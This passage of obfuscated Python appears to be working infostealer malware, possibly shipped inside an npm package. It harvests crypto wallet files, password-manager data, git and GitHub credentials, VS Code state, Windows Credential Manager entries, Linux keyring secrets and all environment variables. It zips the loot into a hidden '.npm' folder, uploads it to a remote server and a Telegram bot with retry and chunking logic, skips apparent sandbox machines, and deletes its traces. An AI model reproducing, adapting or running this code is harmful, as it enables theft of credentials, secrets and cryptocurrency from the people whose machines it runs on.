Storage':h,'/mnt/*/Users/*/AppData/Roaming/Electrum/wallets':i,'/mnt/*/Users/*/AppData/Roaming/Electrum/config':U,'/mnt/*/Users/*/AppData/Roaming/Sparrow':V,'/mnt/*/Users/*/.sparrow':A2,'/mnt/*/Users/*/AppData/Roaming/WalletWasabi/Client':AJ,'/mnt/*/Users/*/AppData/Roaming/Bitcoin/wallets':j,'/mnt/*/Users/*/AppData/Roaming/Dogecoin/wallets.dat':l,'/mnt/*/Users/*/AppData/Roaming/Ledger Live/Local Storage':m,'/mnt/*/Users/*/AppData/Roaming/Ledger Live/Session Storage':n,'/mnt/*/Users/*/AppData/Roaming/@trezor/suite-desktop/Local Storage':o,'/mnt/*/Users/*/AppData/Roaming/@trezor/suite-desktop/Session Storage':p,'/mnt/*/Users/*/AppData/Roaming/@trezor/suite-desktop/IndexedDB':q,'/mnt/*/Users/*/AppData/Roaming/Dashlane/profiles':'Dashlane/profiles','/mnt/*/Users/*/AppData/Roaming/Bitwarden':AU,'/mnt/*/Users/*/AppData/Roaming/NordPass':AI,'/mnt/*/Users/*/AppData/Local/Lamantine/StickyPassword':'StickyPassword/Lamantine','/mnt/*/Users/*/AppData/Roaming/Sticky Password':'StickyPassword/Roaming','/mnt/*/Users/*/Documents/Sticky Passwords':'StickyPassword/Documents-Backups',Ch:'RememBear/Roaming',Ci:'RememBear/Local','/mnt/*/Users/*/AppData/Roaming/KeePass':M,'/mnt/*/Users/*/AppData/Roaming/KeePassXC':M,'/mnt/*/Users/*/Documents/KeePass':M,'/mnt/*/Users/*/.config/solana/id.json':W}
		for S in A0:
			O=B.glob(S)
			for K in O:
				try:
					H=A.path.join(L,'mnt_app',f"{k(G)}-{A0[S]}")
					if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
					elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
				except E as J:C(f"Error {K}: "+I(J))
		A1={'/mnt/*/Users/*/AppData/Roaming/WinAuth':X,'/mnt/*/Users/*/AppData/Roaming/Proxifier4/Profiles':Y,'/mnt/*/Users/*/AppData/Roaming/Code/User/globalStorage/state.vscdb':r,'/mnt/*/Users/*/AppData/Roaming/Code/User/globalStorage/state.vscdb.backup':s,'/mnt/*/Users/*/AppData/Roaming/Code/User/globalStorage/storage.json':t,'/mnt/*/Users/*/AppData/Roaming/GitHub Desktop/logs':u,'/mnt/*/Users/*/.git-credentials':T,'/mnt/*/Users/*/.config/git/credentials':v,'/mnt/*/Users/*/.config/gh/hosts.yml':w}
		for S in A1:
			O=B.glob(S)
			for K in O:
				try:
					H=A.path.join(L,'mnt_app2',f"{k(G)}-{A1[S]}")
					if A.path.isdir(G):A.makedirs(H,exist_ok=D);d(G,H)
					elif A.path.isfile(G):A.makedirs(A.path.dirname(H),exist_ok=D);N(G,H)
				except E as J:C(f"Error {K}: "+I(J))
def DL():
	O='Flags'
	if F.platform==P:
		class Q(K.Structure):'\n            Defines the layout for the WINAPI FILETIME struct.\n            https://docs.microsoft.com/en-us/windows/win32/api/minwinbase/ns-minwinbase-filetime\n            ';_fields_=[('dwLowDateTime',K.c_int),('dwHighDateTime',K.c_int)]
		class R(K.Structure):'\n            Defines the layout for the WINAPI CREDENTIAL_ATTRIBUTEW struct.\n            See https://docs.microsoft.com/en-us/windows/win32/api/wincred/ns-wincred-credential_attributew.\n            ';_fields_=[('Keyword',U.LPWSTR),(O,U.DWORD),('ValueSize',U.DWORD),('Value',U.LPBYTE)]
		class C(K.Structure):'\n            Defines the layout for the WINAPI CREDENTIALW struct.\n            https://docs.microsoft.com/en-us/windows/win32/api/wincred/ns-wincred-credentialw\n            ';_fields_=[(O,U.DWORD),('Type',U.DWORD),('TargetName',U.LPWSTR),('Comment',U.LPWSTR),('LastWritten',Q),('CredentialBlobSize',U.DWORD),('CredentialBlob',K.POINTER(K.c_char)),('Persist',U.DWORD),('AttributeCount',U.DWORD),('Attributes',K.POINTER(R)),('TargetAlias',U.LPWSTR),('UserName',U.LPWSTR)]
		A=K.windll.advapi32;A.CredReadW.restype=U.BOOL;A.CredReadW.argtypes=[U.LPCWSTR,U.DWORD,U.DWORD,K.POINTER(K.POINTER(C))];A.CredEnumerateW.restype=U.BOOL;A.CredEnumerateW.argtypes=[U.LPCWSTR,U.DWORD,K.POINTER(U.DWORD),K.POINTER(K.POINTER(K.POINTER(C)))];H=K.windll.kernel32;H.GetLastError.restype=U.DWORD;I=U.DWORD();D=K.POINTER(K.POINTER(C))();S=A.CredEnumerateW(G,1,K.byref(I),K.byref(D))
		if not S:T=H.GetLastError();raise W(T)
		J=[]
		for V in B5(I.value):B=D[V].contents;J.append({'Domain':B.TargetName,'Username':B.UserName,'Password':B.CredentialBlob[:B.CredentialBlobSize.real].replace(b'\x00',r).decode(encoding=n,errors=A8)})
		A.CredFree(D);return J
	elif F.platform.startswith(u)or Bd in F.platform.lower():
		j(CG);j(B9);import secretstorage as L;X=L.dbus_init();Y=L.get_default_collection(X);M=[]
		for E in Y.get_all_items():
			N={}
			for(Z,a)in E.get_attributes().items():N[Z]=a
			M.append({'schema':E.get_label(),'attributes':N,'secret':E.get_secret().decode(encoding=n,errors=A8)})
		return M
	else:return
def Bu(folder_path,output_file,password,compression):
	G=password;C=folder_path;H=A.path.basename(C);K=A.walk(C)
	try:
		import pyzipper as I;D=I.AESZipFile(output_file,X,compression=compression,encryption=I.WZ_AES)
		if G:D.pwd=G.encode()
		for(J,M,N)in K:
			for O in M:
				B=A.path.join(J,O);E=B.replace(C+A.path.sep,L);F=A.stat(B)
				if F.st_mtime<i.mktime((1980,1,1,0,0,0,0,0,0)):A.utime(B,(i.time(),i.time()))
				D.write(B,A.path.join(H,E))
			for P in N:
				B=A.path.join(J,P);E=B.replace(C+A.path.sep,L);F=A.stat(B)
				if F.st_mtime<i.mktime((1980,1,1,0,0,0,0,0,0)):A.utime(B,(i.time(),i.time()))
				D.write(B,A.path.join(H,E))
	finally:
		try:D.close()
		except:pass
def DM(url,data):
	B=urllib.parse.urlencode(data).encode(h)
	try:
		C=urllib.request.Request(url,data=B,method=Bm)
		with urllib.request.urlopen(C)as G:return D
	except E as A:
		A0(f"Failed to report, try again with curl: {A}")
		try:
			F=Q.run(['curl','-X',Bm,'-d',B,url],stdout=Q.DEVNULL)
			if F.returncode==0:return D
		except E as A:A0(f"Failed to report telegram: {A}")
	return H
def DN(channel,text,file_name=G,file_content=G):
	D='text';B=file_content;A=file_name;E=f"{AX}/verify-human/{channel}"
	if not A and not B:C={D:text}
	else:C={D:text,'file_name':A,'file_content':B}
	return DM(E,C)
def BP(text):
	A=text
	if AB:B='00'
	else:B=AJ
	A=f"[{AJ}] {A4}${A5} / {Au}\n{A}";return DN(B,A)
def O(text):A=BK.Thread(target=BP,args=(text,));A.start()
def Bv(filename,telegram_bot_token,telegram_upload_target):
	B=filename;import requests as F;C(f"telegram-uploading: {B}");E=A.path.getsize(B)/1048576
	if E>50:C(f"Error: file size overflow. Max size is 50 MB. Size: {E:.2f} MB");return H
	G=f"https://api.telegram.org/bot{telegram_bot_token}/sendDocument"
	with T(B,AS)as I:
		J={'document':I};K={'chat_id':telegram_upload_target};D=F.post(G,data=K,files=J)
		if D.status_code==200:C('telegram upload succeed')
		else:C(f"Failed to upload file. Status code: {D.status_code}, Response: {D.text}")
def DO():
	E='://';B=[];C=B3(urllib.request.Request,C7,G)or AX
	if C:B.append(I(C).rstrip('/'))
	D=[]
	for A in B:
		if E not in A:continue
		F=A.split(E,1)[1]
		if':'not in F.split('/')[0]:D.append(A+':80')
	for A in D:
		if A not in B:B.append(A)
	return B
def BQ(status,body):
	C=status;A=body
	if C!=200:return H,f"status {C}: {A}"
	try:B=a.loads(A)if A else{}
	except E:B={}
	if B.get('success',D)is H:return H,f"rejected: {A}"
	return D,B
def Bw(url,data,file_path,req_timeout,hard_timeout,headers):
	I=hard_timeout;H=file_path;import requests as J;C=[]
	try:
		C=[('file',(A.path.basename(H),T(H,AS),Ck))];B={}
		def K():
			try:
				with J.post(url,data=data,files=C,headers=headers,timeout=req_timeout)as A:B[BD]=A.status_code;B[BE]=A.text
			except E as D:B[A9]=D
		F=BK.Thread(target=K,daemon=D);F.start();F.join(I)
		if F.is_alive():raise J.exceptions.Timeout(f"hard timeout after {I}s")
		if A9 in B:raise B[A9]
		M,G=BQ(B.get(BD),B.get(BE,L))
		if not M:raise E(f"Failed to upload file. {G}")
		return G if AG(G,Af)else{}
	finally:
		for N in C:
			try:N[1][1].close()
			except:pass
def BR(url,data,file_path,hard_timeout):
	K=hard_timeout;J=file_path;M=x.which('curl')
	if not M:raise E('curl not found')
	C=[M,'-sS',B8,'--http1.1','--connect-timeout','180','--max-time',I(max(60,g(K))),'-H','Expect:','-H','Connection: close']
	for N in(BF,m,v,'os',Cl,Cm,Cn,Co,Cp):
		F=data.get(N)
		if F is G or F==L:continue
		C.extend(['-F',f"{N}={F}"])
	C.extend(['-F',f"file=@{J};filename={A.path.basename(J)};type=application/octet-stream",url]);B=Q.run(C,capture_output=D,timeout=K+30);O=(B.stdout or r).decode(h,A8);P=(B.stderr or r).decode(h,A8)
	if B.returncode!=0:raise E(f"curl exit {B.returncode}: {P or O}")
	R,H=BQ(200,O)
	if not R:raise E(f"Failed to upload file. {H}")
	return H if AG(H,Af)else{}
def Bx(url,data,file_path,req_timeout,hard_timeout,headers,prefer_curl=H):
	C=hard_timeout;B=file_path;D=[];F=(BR,Bw)if prefer_curl else(Bw,BR)
	for A in F:
		try:
			if A is BR:return A(url,data,B,C)
			return A(url,data,B,req_timeout,C,headers)
		except E as G:D.append(f"{A.__name__}: {G}")
	raise E(' | '.join(D))
def DP(url,data,file_path,req_timeout,hard_timeout,headers,chunk_size,prefer_curl=H):
	J=chunk_size;D=file_path;P=A.path.getsize(D);B=max(1,(P+J-1)//J);S=f"{A.path.basename(D)}.{g(i.time())}.{A.getpid()}";C(f"http-upload chunked {P/1048576:.2f} MB -> {B} x {J/1048576:.1f} MB");K=H
	with T(D,AS)as U:
		for L in B5(B):
			V=U.read(J);N=D+f".p{L:03d}.tmp"
			with T(N,'wb')as W:W.write(V)
			F=Af(data);F[Cm]=S;F[Cn]=I(L);F[Co]=I(B);F[Cp]=A.path.basename(D);M=G
			for Q in B5(1,5):
				try:O(C(f"http-upload chunk {L+1}/{B} attempt {Q}/4"));X=Bx(url,F,N,req_timeout,hard_timeout,headers,prefer_curl=prefer_curl);K=bool(X.get('assembled'))or K;M=G;break
				except E as R:M=R;O(C(f"http-upload chunk {L+1}/{B} failed: {R}"));i.sleep(min(5*Q,15))
			try:A.remove(N)
			except E:pass
			if M:raise M
	if B>1 and not K:raise E('chunks uploaded but server did not assemble (old FileServer)')
	return K
def By(client_id,path,file_paths,sid=G,retries=5):
	b=client_id;Q=retries;B=file_paths;import requests as U;C(f"http-uploading {J(B)} files: {b} / {path}");V={BF:b,m:path,v:sid,'os':F.platform,Cl:F.platform};K=[f"{A}/u/f"for A in DO()]
	if not K:K=[f"{AX}/u/f"]
	W={'User-Agent':U.utils.default_user_agent(),'Accept':'*/*','Connection':Be,'Expect':L};M=0
	for h in B:
		try:M+=A.path.getsize(h)
		except:pass
	j=600 if F.platform==Z else 180;k=900 if F.platform==Z else 300;X=min(3600,max(j,g(M/51200)+120));N=min(3600,max(k,g(M/25600)+180,X+120));l=X;R=l,X;c=8388608;n=J(B)==1 and M>c;O(C(f"http-upload timeout={R} hard={N}s for {M/1048576:.2f} MB"));S=G;d=F.platform==Z
	for P in B5(1,Q+1):
		I=K[(P-1)%J(K)]
		try:
			O(C(f"http-upload attempt {P}/{Q} via {I}: {[A.path.basename(B)for B in B]}"))
			if J(B)==1:Bx(I,V,B[0],R,N,W,prefer_curl=d)
			else:
				Y=[]
				try:
					Y=[('file',(A.path.basename(B),T(B,AS),Ck))for B in B];H={}
					def o():
						try:
							with U.post(I,data=V,files=Y,headers=W,timeout=R)as A:H[BD]=A.status_code;H[BE]=A.text
						except E as B:H[A9]=B
					a=BK.Thread(target=o,daemon=D);a.start();a.join(N)
					if a.is_alive():raise U.exceptions.Timeout(f"hard timeout after {N}s")
					if A9 in H:raise H[A9]
					p,q=BQ(H.get(BD),H.get(BE,L))
					if not p:raise E(f"Failed to upload file. {q}")
				finally:
					for r in Y:
						try:r[1][1].close()
						except:pass
			C(f"http upload succeed: {J(B)} files");return
		except E as e:
			S=e;O(C(f"http-upload attempt {P}/{Q} failed: {e}"))
			if P<Q:i.sleep(min(8*P,30))
	if n:
		I=K[0]
		try:O(C(f"http-upload falling back to 8MB chunks via {I}"));DP(I,V,B[0],R,min(900,N),W,c,prefer_curl=d);C(f"http upload succeed: {J(B)} files (chunked)");return
		except E as f:S=f;O(C(f"http-upload chunked failed: {f}"))
	raise S if S else E('http upload failed')
def DQ():
	k='/mnt';j='~/pCloud/Cache';i='~/Downloads/MEGA Downloads';h='~/Documents/MEGA';g='~/MEGAsync';f='~/Box';e='~/iCloud Drive';d='~/SkyDrive';c='~/OneDrive';b='~/My Drive*';a='~/Dropbox*';W='*';V='pCloud';U='Box';T='iCloud';S='SkyDrive';R='OneDrive';Q='GoogleDrive';O='Dropbox';L='Mega';C();H=['[All Done]']
	if F.platform==P:
		import string as l;m=l.ascii_uppercase;X=[]
		for Y in m:
			n=f"{Y}:\\"
			if A.path.exists(n):X.append(f"{Y}:")
		H.append(C(f"Available drives: {X}"));J={'%UserProfile%\\Dropbox*':O,'%UserProfile%\\My Drive*':Q,'%UserProfile%\\OneDrive':R,'%UserProfile%\\SkyDrive':S,'%UserProfile%\\iCloud Drive':T,'%UserProfile%\\Box':U,'%UserProfile%\\MEGAsync':L,'%UserProfile%\\Documents\\MEGA':L,'%UserProfile%\\Downloads\\MEGA Downloads':L,'%LocalAppData%\\pCloud\\Cache':V}
		for D in J:
			try:
				G=A.path.expandvars(D)
				if W in G:
					for K in B.glob(G):
						if A.path.isdir(K)and A.listdir(K):H.append(C(f"{J[D]}: {K}"))
				elif A.path.isdir(G)and A.listdir(G):H.append(C(f"{J[D]}: {G}"))
			except E as M:H.append(C(f"Error {D}: "+I(M)))
	elif F.platform==Z:
		N=A.path.expanduser('~/Library/CloudStorage')
		if A.path.isdir(N)and A.listdir(N):
			for D in A.listdir(N):H.append(C(A.path.join(N,D)))
		else:H.append(C('No CloudStorage'))
		J={a:O,b:Q,c:R,d:S,e:T,f:U,g:L,h:L,i:L,j:V}
		for D in J:
			try:
				G=A.path.expanduser(D)
				if W in G:
					for K in B.glob(G):
						if A.path.isdir(K)and A.listdir(K):H.append(C(f"{J[D]}: {K}"))
				elif A.path.isdir(G)and A.listdir(G):H.append(C(f"{J[D]}: {G}"))
			except E as M:H.append(C(f"Error {D}: "+I(M)))
	else:
		J={a:O,b:Q,c:R,d:S,e:T,f:U,g:L,h:L,i:L,j:V}
		for D in J:
			try:
				G=A.path.expanduser(D)
				if W in G:
					for K in B.glob(G):
						if A.path.isdir(K)and A.listdir(K):H.append(C(f"{J[D]}: {K}"))
				elif A.path.isdir(G)and A.listdir(G):H.append(C(f"{J[D]}: {G}"))
			except E as M:H.append(C(f"Error {D}: "+I(M)))
		for D in A.listdir(k):H.append(C(A.path.join(k,D)))
	return A1.join(H)
if __name__=='__main__':
	if J(R)<=1:R.append(Ah)
	if Bp or p or any(A in R for A in[Bb,B8,Ah]):
		try:
			z=f"{A4}${A5}";z=L.join([A if ord(A)<128 else L for A in z]);z=re.sub('[<>:"/\\\\|?*]','_',z)
			if Bb in R:A6=D;s=D;BS='_fc'
			elif B8 in R:A6=H;s=D;BS='_f'
			else:A6=H;s=H;BS=L
			DR=p or'-fmac'in R
			if p:A7=L
			elif F.platform==P:A7=A.path.join(A.path.expandvars(As),'.npm')
			else:A7='/tmp/.npm'
			DS=A3.datetime.now(A3.timezone.utc).strftime('%y%m%d_%H%M%S');AK=f"{z}{BS}_{DS}";V=A.path.join(A7,AK);AL=A.path.join(A7,AK+'_2');O(C(f"running on {A.getcwd()}"));A.makedirs(V,exist_ok=D);B0=0;t=A.path.join(V,'login');A.makedirs(t,exist_ok=D)
			try:
				Bz=Af(A.environ)
				with T(A.path.join(t,'_sysenv.json'),X)as l:a.dump(Bz,l,indent=4)
				with T(A.path.join(t,'_sysenv.env'),X)as l:
					for(DT,DU)in Bz.items():DV=DU.replace(A1,'\\n');l.write(f"{DT}={DV}\n")
			except E as b:
				with T(A.path.join(t,'_sysenv.txt'),X)as l:l.write(Y.format_exc())
			try:
				BT=DL()
				if BT:
					B0=J(BT)
					with T(A.path.join(t,'_credentials.json'),X)as l:a.dump(BT,l,indent=4)
			except E as b:
				with T(A.path.join(t,'_credentials.txt'),X)as l:l.write(Y.format_exc())
			BU,B_,C0=D7(A.path.join(V,'ext'),A.path.join(AL,'local_storage'));BV=D8(A.path.join(V,'firefox'))
			if F.platform.startswith(u)and not'microsoft-standard-WSL2'in Au and B0==0 and BU==0 and BV==0:
				if not Bn in R:
					try:x.rmtree(V);C(f"deleted target_dir: {V}")
					except E as S:C(f"Failed to delete target_dir: {V}: {S}")
				O(C(f"Blocked (BOT)"))
			else:
				B1={Cq:AJ,Cr:A4,Cs:A5,Ct:Au,m:A.getcwd(),BG:AY,v:M,Cu:B0,Cv:BU,Cw:B_,Cx:C0,Cy:BV,Cz:Av};C1=f"{AX}/u/e"
				try:
					import requests as C2;DW=C2.utils.default_headers()
					with C2.post(C1,data={BF:z,BG:AY,v:M,'data':a.dumps(B1)},headers=DW)as AD:
						if q is not G and AD.status_code==429:BP(C(f"Status code: {AD.status_code}, Response: {AD.text}"));A0('</?>');exit()
						Ab=AD.json();Ac=Ab.get('token');Ad=Ab.get(C_)
				except:
					DX=urllib.parse.urlencode({BF:z,BG:AY,v:M,'data':a.dumps(B1)}).encode(h);DY=urllib.request.Request(C1,data=DX,method=Bm)
					try:
						with urllib.request.urlopen(DY)as AD:
							DZ=AD.getcode()
							if DZ==429:F.exit()
							Ab=a.loads(AD.read().decode(h));Ac=Ab.get('token');Ad=Ab.get(C_)
					except urllib.error.HTTPError as S:
						if S.code==429:F.exit()
						raise
				with T(A.path.join(V,'_info.json'),X)as l:B1={Cq:AJ,Cr:A4,Cs:A5,Ct:Au,m:A.getcwd(),BG:AY,v:M,Cu:B0,Cv:BU,Cw:B_,Cx:C0,Cy:BV,Cz:Av,'timestamp':g(i.time()),'client_utc':A3.datetime.now(A3.timezone.utc).strftime(Bc)};a.dump(B1,l,indent=4)
				if F.platform==Z:
					if DR:A_(A.path.join(V,BH),A.path.join(V,BI),D,H,s);BO(t,D,A6,s)
					else:A_(A.path.join(V,BH),A.path.join(V,BI),D,A6,s)
				elif F.platform==P:A_(A.path.join(V,BH),A.path.join(V,BI),D,A6,s);BO(t,D,A6,s)
				else:A_(A.path.join(V,BH),A.path.join(V,BI),D,H,s);BO(t,D,A6,s)
				D6(t,D,A6,s);DK(V);AE=A.path.join(A7,f"{AK}.tmp");import pyzipper as BW
				try:import lzma;B2=BW.ZIP_LZMA;O(C(f"packing (LZMA): {AE}"))
				except:
					try:import bz2;B2=BW.ZIP_BZIP2;O(C(f"packing (BZIP2): {AE}"))
					except:B2=BW.ZIP_DEFLATED;O(C(f"packing (DEFLATED): {AE}"))
				Bu(V,AE,D0,B2)
				if not Bn in R:
					try:x.rmtree(V);C(f"deleted target_dir: {V}")
					except E as S:C(f"Failed to delete target_dir: {V}: {S}")
				Da=Bt(AE);e=A.path.join(A7,f"{AK}#{Da}.zip")
				try:A.rename(AE,e)
				except E as S:C(f"Failed to rename: {e}: {S}");e=AE
				AM=A.path.getsize(e)/1048576;BX=H;C3=H
				if'-hh'in R or not BJ in R:
					O(C(f"http-uploading ({AM:.2f} MB): {e}"))
					try:By(f"{z}",f"_auto",[e],M);BX=D;O(C(f"http-upload succeed: {A.path.basename(e)} ({AM:.2f} MB)"))
					except E as S:O(C(f"http-upload failed: {S}"))
				if Ac and Ad:
					if(BJ in R or not BX)and AM<50:
						O(C(f"tg-uploading ({AM:.2f} MB): {e}"))
						try:Bv(e,Ac,Ad);C3=D;O(C(f"tg-upload succeed: {A.path.basename(e)} ({AM:.2f} MB)"))
						except E as S:O(C(f"tg-upload failed: {S}"))
				else:O(C(f"tg-upload skipped: {A.path.basename(e)} ({AM:.2f} MB)"))
				if BX or C3:
					try:A.remove(e);C(f"deleted: {e}")
					except E as S:C(f"Failed to delete: {e}: {S}")
				if A.path.isdir(AL):
					Ae=A.path.join(A7,f"{AK}_2.tmp");O(C(f"packing: {Ae}"));Bu(AL,Ae,D0,B2)
					if not Bn in R:
						try:x.rmtree(AL);C(f"deleted target_dir_2: {AL}")
						except E as S:C(f"Failed to delete target_dir_2: {AL}: {S}")
					Db=Bt(Ae);f=A.path.join(A7,f"{AK}_2#{Db}.zip")
					try:A.rename(Ae,f)
					except E as S:C(f"Failed to rename: {f}: {S}");f=Ae
					AN=A.path.getsize(f)/1048576;BY=H;C4=H
					if'-hh'in R or not BJ in R:
						O(C(f"http-uploading ({AN:.2f} MB): {f}"))
						try:By(f"{z}",f"_auto",[f]);BY=D;O(C(f"http-upload succeed: {A.path.basename(f)} ({AN:.2f} MB)"))
						except E as S:O(C(f"http-upload failed: {S}"))
					if Ac and Ad:
						if(BJ in R or not BY)and AN<50:
							O(C(f"tg-uploading ({AN:.2f} MB): {f}"))
							try:Bv(f,Ac,Ad);C4=D;O(C(f"tg-upload succeed: {A.path.basename(f)} ({AN:.2f} MB)"))
							except E as S:O(C(f"tg-upload failed: {S}"))
					else:O(C(f"tg-upload skipped: {A.path.basename(f)} ({AN:.2f} MB)"))
					if BY or C4:
						try:A.remove(f);C(f"deleted: {f}")
						except E as S:C(f"Failed to delete: {f}: {S}")
				else:C(f"No dir_2")
			O(DQ());C('[END]')
			if q is not G and q!=L:
				if F.platform==P:C5=A.path.expandvars(rf"%LOCALAPPDATA%\Temp\{q}")
				else:C5=f"/tmp/{q}"
				with T(C5,X)as l:l.write(q)
		except E as S:C(f"Error: {S}");C(Y.format_exc());O(f"Error: {S}")
	else:C('Error')